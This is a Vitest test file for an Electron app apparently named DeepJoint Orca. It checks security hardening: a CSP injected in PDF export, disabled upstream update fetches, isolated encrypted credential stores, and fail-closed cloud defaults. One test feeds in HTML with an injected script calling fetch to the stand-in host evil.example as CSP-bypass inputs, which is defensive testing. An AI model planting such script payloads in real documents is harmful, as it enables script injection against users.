import { EventEmitter } from 'node:events'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { homedir, tmpdir } from 'node:os'
import { join, resolve, win32 } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type * as PrereleaseFeed from './updater/releases/updater-prerelease-feed'

const { netFetch, mainHttpFetch, fetchNewerReleaseTagsWithReadiness, autoUpdater, nativeUpdater } =
  await vi.hoisted(async () => {
    const { EventEmitter: HoistedEmitter } = await import('node:events')
    return {
      netFetch: vi.fn(),
      mainHttpFetch: vi.fn(),
      fetchNewerReleaseTagsWithReadiness: vi.fn(async () => ({
        state: 'ready' as const,
        tags: ['v9.9.9']
      })),
      autoUpdater: Object.assign(new HoistedEmitter(), {
        setFeedURL: vi.fn(),
        checkForUpdates: vi.fn(async () => undefined),
        downloadUpdate: vi.fn(async () => []),
        quitAndInstall: vi.fn()
      }),
      nativeUpdater: new HoistedEmitter()
    }
  })

vi.mock('electron', () => ({
  app: Object.assign(new EventEmitter(), {
    getPath: (name: string) => join(tmpdir(), name),
    isPackaged: true,
    getVersion: () => '1.4.214'
  }),
  autoUpdater: nativeUpdater,
  BrowserWindow: Object.assign(vi.fn(), {
    getAllWindows: () => [],
    fromWebContents: () => null
  }),
  ipcMain: { handle: vi.fn(), removeHandler: vi.fn(), on: vi.fn(), removeAllListeners: vi.fn() },
  net: { fetch: netFetch },
  powerMonitor: new EventEmitter(),
  session: { fromPartition: vi.fn() },
  webContents: { fromId: () => null }
}))

vi.mock('./network/http-client', () => ({
  getMainHttpClient: () => ({ fetch: mainHttpFetch, proxySession: () => null })
}))

vi.mock('./updater/electron-updater-loader', () => ({
  loadElectronAutoUpdater: () => autoUpdater
}))
vi.mock('./updater/mac-install/macos-shipit-scheduling', () => ({
  configureMacShipItScheduling: vi.fn()
}))
vi.mock('./updater/releases/updater-prerelease-feed', async (original) => ({
  ...(await original<typeof PrereleaseFeed>()),
  fetchNewerReleaseTagsWithReadiness
}))
vi.mock('./updater/updater-lifecycle-diagnostics', () => ({ recordUpdaterLifecycle: vi.fn() }))

import { parseBotAccessRequestDeepLink, parseBotDeepLink } from '../shared/bot-deep-link'
import { parseConnectorLinkUrl } from '../shared/connectors/connector-return-link-url'
import { getDefaultPersistedState } from '../shared/orca-profiles/constants'
import { _resetSecretStoreForTests, setSecretStore } from '../shared/secure-storage/secret-store'
import { parseSkillShareId } from '../shared/skills/sharing/skill-share-link'
import { readModelsNeedingCliUpdate } from './agent-cli-update/agent-cli-model-requirements'
import { resolveArtifactCloudApiUrl } from './artifacts/artifact-cloud-config'
import { getSecretPath } from './bitbucket/credential-store'
import { botToolCredentialsPath } from './bots/bot-tool-credentials'
import { importCookiesFromSafari } from './browser/cookies/sources/browser-cookie-safari-import'
import { resolveConnectorOrigin } from './connector-cloud/connector-origin'
import { createEncryptedApiKeyFileStore } from './credentials/encrypted-api-key-file-store'
import { getDaemonHostRootDir } from './daemon/executable-host/windows/daemon-host-relocation'
import { submitFeedback } from './ipc/feedback/feedback'
import { getTokenDir } from './jira/site-credential-store'
import { injectExportCspMeta, PDF_EXPORT_CSP } from './lib/html-to-pdf'
import { getWorkspaceFilePath } from './linear/accounts/linear-credential-paths'
import { getMiniMaxCookiePath, saveMiniMaxSessionCookie } from './minimax/minimax-cookie-store'
import { getMacosNotificationBundleId } from './notifications/macos-notification-bundle-id'
import { orcadCredentialRoot } from './orcad/credentials/orcad-plaintext-credential-migration'
import { resolvePushGatewayOrigin } from './runtime/push/push-gateway-origin'
import { getOpenAiKeyPath, saveOpenAiSpeechApiKey } from './speech/openai-api-key-store'
import { ensureWindowsAppDataPath } from './startup/windows-startup/windows-app-data-path'
import { defaultTelegramCredentialStorePath } from './telegram/telegram-credential-store'
import { defaultTelegramStatePath } from './telegram/telegram-state-store'
import { UpdaterSetup } from './updater/lifecycle/updater-setup'
import { isOrcaPreferencesDomain } from './window/desktop-integration/macos-press-and-hold-default'

describe('Stage 2.6 cleanroom hardening & coexistence boundaries', () => {
  let tempDir: string

  beforeEach(() => {
    tempDir = mkdtempSync(join(tmpdir(), 'deepjoint-stage-2-6-'))
    netFetch.mockReset()
    mainHttpFetch.mockReset()
    fetchNewerReleaseTagsWithReadiness.mockClear()
    autoUpdater.removeAllListeners()
    nativeUpdater.removeAllListeners()
    autoUpdater.setFeedURL.mockClear()
    autoUpdater.checkForUpdates.mockClear()
  })

  afterEach(() => {
    _resetSecretStoreForTests()
    vi.unstubAllEnvs()
    vi.unstubAllGlobals()
    rmSync(tempDir, { recursive: true, force: true })
  })

  it('O-01: prevents HTML comment <head> and pre-<head> script CSP bypasses in PDF export', () => {
    const commentBypass = '<!--<head>--><script>fetch("https://evil.example")</script><p>x</p>'
    const hardenedComment = injectExportCspMeta(commentBypass)
    expect(hardenedComment.indexOf(PDF_EXPORT_CSP)).toBeGreaterThan(-1)
    expect(hardenedComment.indexOf(PDF_EXPORT_CSP)).toBeLessThan(
      hardenedComment.indexOf('<script>')
    )

    const preHeadScript =
      '<script>fetch("https://evil.example")</script><head><title>x</title></head>'
    const hardenedPreHead = injectExportCspMeta(preHeadScript)
    expect(hardenedPreHead.indexOf(PDF_EXPORT_CSP)).toBeLessThan(
      hardenedPreHead.indexOf('<script>')
    )
  })

  it('O-02 & O-04: disables default background CLI update checks, workspace trust pre-seeding, and upstream raw GitHub model fetches', async () => {
    const defaults = getDefaultPersistedState('/tmp/clean-home').settings
    expect(defaults.checkAgentCliUpdates).toBe(false)
    expect(defaults.agentWorkspaceTrustEnabled).toBe(false)
    expect(defaults.artifactSharingEnabled).toBe(false)

    await readModelsNeedingCliUpdate('claude', '0.0.1', '99.0.0')
    expect(mainHttpFetch).not.toHaveBeenCalled()
  })

  it('O-03: pins custom update feeds directly without probing github.com/stablyai/orca and disables upstream release build listings', async () => {
    const updater = new UpdaterSetup()
    expect(updater.getRemoteServerUpdateSupport().automatic).toBe(false)
    expect(await updater.listAvailableReleaseBuilds('stable')).toEqual([])

    updater.setupAutoUpdater(null, {
      customFeedUrl: 'https://updates.deepjoint.example/feed',
      getAutomaticUpdateMode: () => 'off',
      getLastUpdateCheckAt: Date.now
    })
    updater.checkForUpdatesFromMenu()
    await Promise.resolve()
    await Promise.resolve()

    expect(fetchNewerReleaseTagsWithReadiness).not.toHaveBeenCalled()
    expect(autoUpdater.setFeedURL).toHaveBeenLastCalledWith(
      expect.objectContaining({
        provider: 'generic',
        url: 'https://updates.deepjoint.example/feed'
      })
    )
  })

  it('O-04: isolates all credential stores under ~/.deepjoint-orca, forbids plaintext fallbacks, and blocks Safari cookie reads by default', async () => {
    const expectedRoot = join(homedir(), '.deepjoint-orca')
    const store = createEncryptedApiKeyFileStore({
      fileName: 'deepseek-api-key.enc',
      envelopePrefix: 'orca-deepseek-api-key:v1:',
      providerLabel: 'DeepSeek',
      logScope: 'deepseek'
    })
    for (const candidatePath of [
      store.envelopeFile().path,
      getMiniMaxCookiePath(),
      getSecretPath(),
      botToolCredentialsPath('/tmp/bot-a'),
      getTokenDir(),
      getWorkspaceFilePath(),
      orcadCredentialRoot(),
      getOpenAiKeyPath(),
      defaultTelegramCredentialStorePath(),
      defaultTelegramStatePath()
    ]) {
      expect(candidatePath.startsWith(expectedRoot)).toBe(true)
    }

    setSecretStore({
      isEncryptionAvailable: () => false,
      encryptString: () => Buffer.alloc(0),
      decryptString: () => '',
      describeProtectionGap: () => 'unavailable'
    })
    await expect(store.save('sk-test-123')).rejects.toThrow(/OS secret encryption is unavailable/)
    await expect(saveMiniMaxSessionCookie('sid=abc')).rejects.toThrow(
      /OS secret encryption is unavailable/
    )
    await expect(saveOpenAiSpeechApiKey('sk-openai-123')).rejects.toThrow(
      /OS secret encryption is unavailable/
    )

    const safariResult = await importCookiesFromSafari(
      {
        family: 'safari',
        label: 'Safari',
        cookiesPath: join(tempDir, 'Cookies.binarycookies'),
        profiles: [],
        selectedProfile: 'default'
      },
      'persist:test'
    )
    expect(safariResult.ok).toBe(false)
  })

  it('O-07, O-08, O-10 & O-20: enforces macOS/Windows coexistence paths, packaged cloud fail-closed defaults, and symmetric deepjoint-orca:// parsing', async () => {
    const repoRoot = resolve(import.meta.dirname, '../..')
    const macCliScript = readFileSync(join(repoRoot, 'resources/darwin/bin/orca'), 'utf8')
    expect(macCliScript).toContain('$CONTENTS/MacOS/DeepJoint Orca')
    const swiftTrust = readFileSync(
      join(
        repoRoot,
        'native/computer-use-macos/Sources/OrcaComputerUseMacOSCore/TrustedOrcaApplication.swift'
      ),
      'utf8'
    )
    expect(swiftTrust).toContain('"com.deepjoint.orca"')
    expect(getMacosNotificationBundleId()).toBe('com.deepjoint.orca')
    expect(isOrcaPreferencesDomain('com.deepjoint.orca')).toBe(true)

    vi.stubEnv('LOCALAPPDATA', 'C:\\Users\\alice\\AppData\\Local')
    expect(getDaemonHostRootDir()).toContain('DeepJointOrca')

    const recordedPaths = new Map<string, string>()
    ensureWindowsAppDataPath(
      {
        getPath: () => 'C:\\Users\\alice\\AppData\\Roaming',
        setPath: (name, value) => {
          recordedPaths.set(name, value)
        },
        getName: () => 'DeepJoint Orca',
        commandLine: { hasSwitch: () => false }
      },
      {},
      'win32'
    )
    expect(recordedPaths.get('userData')).toBe(
      win32.join('C:\\Users\\alice\\AppData\\Roaming', 'deepjoint-orca')
    )

    expect(resolvePushGatewayOrigin({}, true)).toBe('')
    expect(resolveConnectorOrigin({}, true)).toBe('')
    expect(() => resolveArtifactCloudApiUrl(undefined, {}, true)).toThrow(/ORCA_ARTIFACTS_API_URL/)
    const feedbackResult = await submitFeedback({
      feedback: 'test',
      submitAnonymously: true,
      githubLogin: null,
      githubEmail: null
    })
    expect(feedbackResult.ok).toBe(false)
    expect(netFetch).not.toHaveBeenCalled()

    const validToken = 'a'.repeat(43)
    expect(parseBotDeepLink('deepjoint-orca://bot/bot-1')).toEqual({ botId: 'bot-1' })
    expect(
      parseBotAccessRequestDeepLink(`deepjoint-orca://bot/access-request?t=${validToken}`)
    ).toEqual({ token: validToken })
    expect(parseConnectorLinkUrl('deepjoint-orca://github/link?t=abc_123')).toEqual({
      source: 'github',
      token: 'abc_123'
    })
    expect(parseSkillShareId('deepjoint-orca://skills/share/share_123')).toBe('share_123')
  })
})
